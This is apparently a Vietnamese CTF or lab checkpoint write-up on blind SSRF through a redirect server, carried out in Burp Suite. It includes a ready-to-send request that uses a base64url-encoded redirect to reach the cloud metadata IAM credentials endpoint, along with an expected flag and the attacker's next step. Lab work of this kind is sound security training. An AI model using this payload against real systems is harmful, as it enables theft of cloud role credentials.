# CP3 - Redirect SSRF Nhung Van Blind Bang Burp Suite

## Muc Tieu

Chung minh app chi validate URL ban dau. Khi URL ban dau la `redirect-server`, victim cho phep request. Sau do redirect-server tro toi metadata service noi bo.

O CP nay redirect chain chua kich hoat diagnostic/error state, nen SSRF van la blind: metadata co the bi fetch server-side, nhung client khong thay body.

## Target Da Chuan Bi

Metadata role list:

```text
http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

Base64url cua target tren:

```text
aHR0cDovLzE2OS4yNTQuMTY5LjI1NC9sYXRlc3QvbWV0YS1kYXRhL2lhbS9zZWN1cml0eS1jcmVkZW50aWFscy8
```

`stopAt=1` lam redirect-server redirect thang toi metadata bang `302`, khong tao chuoi 305.

## Thuc Hien Tren Burp

Dan request sau vao Repeater va bam Send:

```http
GET /auth/callback?return_url=http%3A%2F%2Fredirect-server%3A5000%2Fredir%3Fto%3DaHR0cDovLzE2OS4yNTQuMTY5LjI1NC9sYXRlc3QvbWV0YS1kYXRhL2lhbS9zZWN1cml0eS1jcmVkZW50aWFscy8%26stopAt%3D1 HTTP/1.1
Host: localhost:5003
Connection: close

```

## Ket Qua Mong Doi

Response chi la loi chung:

```json
{
  "ok": false,
  "error": "upstream manifest is invalid"
}
```

Khong duoc thay:

```text
FLAG{imds_role_discovery_via_redirect_state}
chain
upstream diagnostic report
```

## Y Nghia

SSRF da xay ra qua redirect, nhung chua co leak body. Day la trang thai blind SSRF:

```text
victim -> redirect-server -> 169.254.169.254
```

Muon doc duoc body, attacker can lam app roi vao diagnostic/error state truoc khi hop cuoi tra response.
